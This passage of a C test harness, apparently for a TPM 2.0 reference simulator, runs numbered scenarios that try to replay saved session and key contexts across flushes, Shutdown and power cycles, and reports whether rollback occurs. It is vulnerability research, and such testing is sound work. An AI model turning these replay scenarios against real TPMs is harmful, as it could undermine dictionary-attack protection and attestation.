    MUST("TPM2_ContextSave (B)", ContextSave(hB, &ctxB));
    MUST("TPM2_Shutdown(STATE)", Shutdown(SU_STATE_));
    MUST("TPM2_FlushContext (B, after Shutdown)", FlushContext(hB));
    printf("    [internal] contextArray slot of B = %u\n",
           (unsigned)gr.contextArray[hB & 0x00FFFFFF]);
    DumpState("after FlushContext (B)");
    printf("  -- power cycle --\n");
    PowerCycle();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    printf("    [internal] contextArray slot of B = %u\n",
           (unsigned)gr.contextArray[hB & 0x00FFFFFF]);
    DumpState("after power cycle + Startup");
    rc = ContextLoad(&ctxB);
    CHECK_RC("TPM2_ContextLoad (B, flushed before power cycle)", rc);
    if(rc == 0)
    {
        printf("RESULT: ROLLBACK OBSERVED - a session context that was flushed is "
               "loadable again\n");
        return 1;
    }
    printf("RESULT: flushed session context stays flushed\n");
    return 0;
}

int main(int argc, char** argv)
{
    int scenario = (argc > 1) ? atoi(argv[1]) : 3;
    int result;
    switch(scenario)
    {
        case 1:
            result = Scenario1();
            break;
        case 2:
            result = Scenario2();
            break;
        case 3:
            printf("Scenario 3: replay across TPM Restart (Startup(CLEAR)), noDA key\n");
            result = Replay(ATTR_SIGN_NODA, SU_CLEAR_, 0);
            break;
        case 4:
            printf("Scenario 4: replay across TPM Resume (Startup(STATE)), noDA key\n");
            result = Replay(ATTR_SIGN_NODA, SU_STATE_, 0);
            break;
        case 5:
            result = Scenario5();
            break;
        case 6:
            printf("Scenario 6: same as 3 but the key is subject to dictionary-attack "
                   "protection (noDA clear)\n");
            result = Replay(ATTR_SIGN_DA, SU_CLEAR_, 0);
            break;
        case 7:
            printf("Scenario 7: replay with a RESTRICTED signing key (attestation-key "
                   "style) using hash tickets\n");
            result = Replay(ATTR_RESTRICTED_NODA, SU_CLEAR_, 1);
            break;
        case 10:
            printf("Scenario 10: same as 6 (key subject to dictionary-attack protection) "
                   "but authorized by a policy session\n");
            s_policyMode = 1;
            result       = Replay(ATTR_SIGN_DA_POLICY, SU_CLEAR_, 0);
            break;
        case 8:
            result = Scenario8();
            break;
        case 9:
            result = Scenario9();
            break;
        default:
            printf("unknown scenario\n");
            result = 2;
    }
    printf("exit code %d\n\n", result);
    return result;
}
